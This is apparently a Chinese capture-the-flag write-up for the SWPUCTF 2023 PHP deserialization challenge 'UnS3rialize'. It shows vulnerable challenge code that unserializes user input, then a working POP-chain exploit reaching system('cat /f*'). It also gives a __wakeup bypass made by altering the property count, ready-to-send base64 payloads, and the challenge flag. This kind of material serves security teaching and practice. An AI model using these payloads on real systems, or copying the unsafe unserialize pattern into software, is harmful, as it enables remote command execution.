---
title: "[SWPUCTF 2023] UnS3rialize：__destruct→__toString→__get→__invoke 四环 POP 链 + 绕过 __wakeup"
date: 2026-12-19 14:26:00 +0800
categories: [CTF竞赛]
tags: [CTF, PHP反序列化, POP链, __invoke, __get, __toString, __destruct, __wakeup绕过, WP]
---

{% raw %}
SWPUCTF 2023 秋季新生赛的一道 PHP 反序列化 POP 链题，把 __destruct → __toString → __get → __invoke 四个魔术方法串成一条链，最后落到 system($cmd) 执行 cat /f*。触发顺序是：F 对象销毁时 __destruct 检查 user==='SWPU' 且 passwd==='NSS'，通过后就 echo "your notes".$this->notes，把 notes 当字符串拼接触发 T::__toString；__toString 返回 $this->sth->var 读取不存在属性触发 C::__get；__get 把 whoami 当函数调用，触发 NSS::__invoke 里的 system($this->cmd)。唯一的坎是 NSS::__wakeup 会把 cmd 改回 echo Welcome to NSSCTF，绕过方法是把序列化串里 F 对象后面的属性个数从 3 改成 4（属性数比声明的多一个，wakeup 的赋值就落不到真 cmd 上）。文章给出从类定义、serialize 原始输出、改属性个数、base64 编码到 ?ser= 传参的完整 exp 和 payload，flag NSSCTF{a3d08441-fd77-4be4-97ad-7a208be5e21f}。

## [SWPUCTF 2023 秋季新生赛]UnS3rialize
```
 <?php
highlight_file(__FILE__);
error_reporting(0);
class NSS
{
    public $cmd;
    function __invoke()
    {
        echo "Congratulations!!!You have learned to construct a POP chain<br/>";
        system($this->cmd);
    }
    function __wakeup()
    {
        echo "W4keup!!!<br/>";
        $this->cmd = "echo Welcome to NSSCTF";
    }
}

class C
{
    public $whoami;
    function __get($argv)
    {
        echo "what do you want?";
        $want = $this->whoami;
        return $want();
    }
}

class T
{
    public $sth;
    function __toString()
    {
        echo "Now you know how to use __toString<br/>There is more than one way to trigger";
        return $this->sth->var;
    }
}

class F
{
    public $user = "nss";
    public $passwd = "ctf";
    public $notes;
    function __construct($user, $passwd)
    {
        $this->user = $user;
        $this->passwd = $passwd;
    }
    function __destruct()
    {
        if ($this->user === "SWPU" && $this->passwd === "NSS") {
                echo "Now you know how to use __construct<br/>";
                echo "your notes".$this->notes;
        }else{
            die("N0!");
        }
    }
}

if (isset($_GET['ser'])) {
    $ser = unserialize(base64_decode($_GET['ser']));
} else {
    echo "Let's do some deserialization :)";
}
Let's do some deserialization :)
```
触发NSS的invoke需要C的get，触发C的get需要T的tostring，触发T的tostring需要F的destruct，链子达成
exp
```
<?php
class NSS
{
    public $cmd;
}
class C
{
    public $whoami;
}
class T
{
    public $sth;
}
class F
{
    public $user = "SWPU";
    public $passwd = "NSS";
    public $notes;
}

$a = new F();
$a->notes = new T();
$a->notes->sth = new C();
$a->notes->sth->whoami = new NSS();
$a->notes->sth->whoami->cmd = 'cat /f*';
echo serialize($a);
```
输出
```

O:1:"F":3:{s:4:"user";s:4:"SWPU";s:6:"passwd";s:3:"NSS";s:5:"notes";O:1:"T":1:{s:3:"sth";O:1:"C":1:{s:6:"whoami";O:3:"NSS":1:{s:3:"cmd";s:7:"cat /f*";}}}}
```
需要绕过wakeup
把F后面的属性个数3改成4，然后base64再编码
```

O:1:"F":4:{s:4:"user";s:4:"SWPU";s:6:"passwd";s:3:"NSS";s:5:"notes";O:1:"T":1:{s:3:"sth";O:1:"C":1:{s:6:"whoami";O:3:"NSS":1:{s:3:"cmd";s:7:"cat /f*";}}}}
```
```
TzoxOiJGIjo0OntzOjQ6InVzZXIiO3M6NDoiU1dQVSI7czo2OiJwYXNzd2QiO3M6MzoiTlNTIjtzOjU6Im5vdGVzIjtPOjE6IlQiOjE6e3M6Mzoic3RoIjtPOjE6IkMiOjE6e3M6Njoid2hvYW1pIjtPOjM6Ik5TUyI6MTp7czozOiJjbWQiO3M6NzoiY2F0IC9mKiI7fX19fQo=
```
```
?ser=TzoxOiJGIjo0OntzOjQ6InVzZXIiO3M6NDoiU1dQVSI7czo2OiJwYXNzd2QiO3M6MzoiTlNTIjtzOjU6Im5vdGVzIjtPOjE6IlQiOjE6e3M6Mzoic3RoIjtPOjE6IkMiOjE6e3M6Njoid2hvYW1pIjtPOjM6Ik5TUyI6MTp7czozOiJjbWQiO3M6NzoiY2F0IC9mKiI7fX19fQo=
```
![image-20261219142605-s6djvqd](https://toxic1-sudo.github.io/assets/posts/swpuctf2023-uns3rialize-pop-chain/image-20261219142605-s6djvqd.png)
得到flag
```
NSSCTF{a3d08441-fd77-4be4-97ad-7a208be5e21f}
```
{% endraw %}
